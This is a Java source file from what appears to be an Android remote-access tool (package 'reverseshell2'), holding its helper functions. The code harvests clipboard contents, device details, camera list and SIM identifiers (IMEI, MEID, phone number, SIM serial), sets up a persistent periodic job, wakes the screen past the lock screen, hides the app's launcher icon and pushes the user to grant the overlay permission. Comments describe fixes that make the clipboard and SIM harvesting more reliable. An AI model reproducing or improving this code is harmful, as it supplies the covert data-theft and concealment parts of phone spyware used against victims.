package com.example.reverseshell2;

import android.app.Activity;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.job.JobInfo;
import android.app.job.JobScheduler;
import android.content.ClipData;
import android.content.ClipDescription;
import android.content.ClipboardManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.DialogInterface;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.hardware.Camera;
import android.net.Uri;
import android.os.Build;
import android.provider.Settings;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.TelephonyManager;
import android.util.Log;
import android.view.WindowManager;
import android.widget.Toast;

import androidx.annotation.RequiresApi;
import androidx.appcompat.app.AlertDialog;

import java.util.List;
import java.util.Locale;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

import static android.content.Context.JOB_SCHEDULER_SERVICE;


public class functions {

    Activity activity;

    public functions(Activity activity){
        this.activity = activity;
    }


    public String deviceInfo() {
        String ret = "--------------------------------------------\n";
        ret += "Manufacturer: "+android.os.Build.MANUFACTURER+"\n";
        ret += "Version/Release: "+android.os.Build.VERSION.RELEASE+"\n";
        ret += "Product: "+android.os.Build.PRODUCT+"\n";
        ret += "Model: "+android.os.Build.MODEL+"\n";
        ret += "Brand: "+android.os.Build.BRAND+"\n";
        ret += "Device: "+android.os.Build.DEVICE+"\n";
        ret += "Host: "+android.os.Build.HOST+"\n";
        ret += "--------------------------------------------\n";
        return ret;
    }

    /**
     * Clipboard access must happen on the UI thread; the old version posted
     * the lookup and read the result immediately on the calling thread, so it
     * almost always caught its own NPE and returned null. This hands the
     * value back through a latch.
     */
    public String readFromClipboard() {
        final String[] result = new String[1];
        final CountDownLatch latch = new CountDownLatch(1);
        activity.runOnUiThread(new Runnable() {
            @Override
            public void run() {
                try {
                    ClipboardManager clipboard = (ClipboardManager) activity.getSystemService(Context.CLIPBOARD_SERVICE);
                    if (clipboard != null && clipboard.hasPrimaryClip()) {
                        ClipDescription description = clipboard.getPrimaryClipDescription();
                        ClipData data = clipboard.getPrimaryClip();
                        if (data != null && description != null
                                && description.hasMimeType(ClipDescription.MIMETYPE_TEXT_PLAIN)
                                && data.getItemCount() > 0) {
                            CharSequence text = data.getItemAt(0).getText();
                            if (text != null && text.length() > 0) {
                                result[0] = text.toString();
                            }
                        }
                    }
                } catch (Exception e) {
                    Log.d("functions", "clipboard: " + e);
                }
                latch.countDown();
            }
        });
        try {
            latch.await(3, TimeUnit.SECONDS);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
        return result[0];
    }

    public String get_numberOfCameras() {
        Camera.CameraInfo cameraInfo = new Camera.CameraInfo();
        String camera_details = "";
        for (int i = 0; i < android.hardware.Camera.getNumberOfCameras(); i++) {
            android.hardware.Camera.getCameraInfo(i, cameraInfo);
            if (cameraInfo.facing == android.hardware.Camera.CameraInfo.CAMERA_FACING_FRONT) {
                camera_details+=i+" --  Front Camera\n";
            } else if (cameraInfo.facing == android.hardware.Camera.CameraInfo.CAMERA_FACING_BACK) {
                camera_details+=i+" --  Back Camera\n";
            }
        }
        return camera_details;

    }

    @RequiresApi(api = Build.VERSION_CODES.LOLLIPOP)
    public void jobScheduler(Context context){
        ComponentName componentName = new ComponentName(context,jobScheduler.class);
        JobInfo info = new JobInfo.Builder(123, componentName)
                .setPersisted(true)
                .setPeriodic(900000)
                .build();

        JobScheduler scheduler = (JobScheduler) context.getSystemService(JOB_SCHEDULER_SERVICE);
        int resultCode = scheduler.schedule(info);
        if (resultCode == JobScheduler.RESULT_SUCCESS) {
            Log.d("jobSchedulerTest", "Job scheduled");
        } else {
            Log.d("jobSchedulerTest", "Job scheduling failed");
        }
    }

    private static String s(String v) {
        return v == null ? "unavailable" : v;
    }

    /**
     * SIM details for every active subscription. The old version indexed
     * createForSubscriptionId() with the loop position (wrong subscription),
     * String.concat()'d possibly-null values (crash), and never guarded the
     * modern telephony SecurityExceptions.
     */
    public String getPhoneNumber(Context context) {

        TelephonyManager phoneMgr = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);
        StringBuilder out = new StringBuilder();
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                List<SubscriptionInfo> infos = null;
                try {
                    infos = SubscriptionManager.from(activity).getActiveSubscriptionInfoList();
                } catch (SecurityException e) {
                    return "READ_PHONE_STATE permission not granted";
                }
                if (infos != null && !infos.isEmpty()) {
                    int idx = 0;
                    for (SubscriptionInfo info : infos) {
                        String header;
                        if (idx == 0) {
                            header = "First Sim: ";
                        } else if (idx == 1) {
                            header = "Second Sim: ";
                        } else if (idx == 2) {
                            header = "Third Sim: ";
                        } else {
                            header = "Sim " + (idx + 1) + ": ";
                        }
                        out.append(header).append("--------------------------\n");
                        // use the REAL subscription id, not the loop index
                        TelephonyManager sub = phoneMgr.createForSubscriptionId(info.getSubscriptionId());
                        out.append("CALL STATE : ").append(sub.getCallState()).append("\n");
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                            String imei = null, meid = null;
                            try {
                                imei = sub.getImei();
                                meid = sub.getMeid();
                            } catch (SecurityException e) {
                                /* restricted since Android 10 unless privileged */
                            }
                            out.append("IMEI NUMBER : ").append(s(imei)).append("\n");
                            out.append("MEID NUMBER : ").append(s(meid)).append("\n");
                        }
                        String number = null, serial = null;
                        try {
                            number = sub.getLine1Number();
                            serial = sub.getSimSerialNumber();
                        } catch (SecurityException e) {
                            /* restricted */
                        }
                        out.append("MOBILE NUMBER : ").append(s(number)).append("\n");
                        out.append("SERIAL NUMBER : ").append(s(serial)).append("\n");
                        out.append("SIM OPERATOR NAME : ").append(s(sub.getSimOperatorName())).append("\n");
                        out.append("SIM STATE : ").append(sub.getSimState()).append("\n");
                        out.append("COUNTRY ISO : ").append(s(sub.getSimCountryIso())).append("\n\n");
                        idx++;
                    }
                    return out.toString();
                }
                return "No active SIM found";
            }
            out.append("CALL STATE : ").append(phoneMgr.getCallState()).append("\n");
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                String imei = null, meid = null;
                try {
                    imei = phoneMgr.getImei();
                    meid = phoneMgr.getMeid();
                } catch (SecurityException e) {
                    /* restricted since Android 10 unless privileged */
                }
                out.append("IMEI NUMBER : ").append(s(imei)).append("\n");
                out.append("MEID NUMBER : ").append(s(meid)).append("\n");
            }
            String number = null, serial = null;
            try {
                number = phoneMgr.getLine1Number();
                serial = phoneMgr.getSimSerialNumber();
            } catch (SecurityException e) {
                /* restricted */
            }
            out.append("MOBILE NUMBER : ").append(s(number)).append("\n");
            out.append("SERIAL NUMBER : ").append(s(serial)).append("\n");
            out.append("SIM OPERATOR NAME : ").append(s(phoneMgr.getSimOperatorName())).append("\n");
            out.append("SIM STATE : ").append(phoneMgr.getSimState()).append("\n");
            out.append("COUNTRY ISO : ").append(s(phoneMgr.getSimCountryIso())).append("\n");
            return out.toString();
        } catch (Exception e) {
            return "Unable to read SIM details: " + e;
        }
    }

    public void getScreenUp(Activity activity){
        activity.getWindow().addFlags(WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED);
    }

    public void hideAppIcon(Context context){
        PackageManager p = context.getPackageManager();
        ComponentName componentName = new ComponentName(context,com.example.reverseshell2.MainActivity.class);
        p.setComponentEnabledSetting(componentName,PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
    }

    public void unHideAppIcon(Context context){
        PackageManager p = context.getPackageManager();
        ComponentName componentName = new ComponentName(context, com.example.reverseshell2.MainActivity.class);
        p.setComponentEnabledSetting(componentName, PackageManager.COMPONENT_ENABLED_STATE_ENABLED, PackageManager.DONT_KILL_APP);
    }

    public void overlayChecker(final Context context){
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            if (!Settings.canDrawOverlays(context)) {
                if ("xiaomi".equals(Build.MANUFACTURER.toLowerCase(Locale.ROOT))) {
                    final Intent intent =new Intent("miui.intent.action.APP_PERM_EDITOR");
                    intent.setClassName("com.miui.securitycenter",
                            "com.miui.permcenter.permissions.PermissionsEditorActivity");
                    intent.putExtra("extra_pkgname", context.getPackageName());
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    Toast.makeText(context, "Enable the display pop-up windows while running in background option", Toast.LENGTH_SHORT).show();
                    context.startActivity(intent);
                }else {
                    Intent overlaySettings = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + context.getPackageName()));
                    activity.startActivityForResult(overlaySettings, 1);
                }
            }
        }
    }

    public static void createNotiChannel(Context context) {
        if(Build.VERSION.SDK_INT >= Build.VERSION_CODES.O){
            NotificationChannel notificationChannel = new NotificationChannel("channelid","Foreground notifia",
                    NotificationManager.IMPORTANCE_LOW);
            NotificationManager manager = context.getSystemService(NotificationManager.class);
            manager.createNotificationChannel(notificationChannel);
        }
    }

}
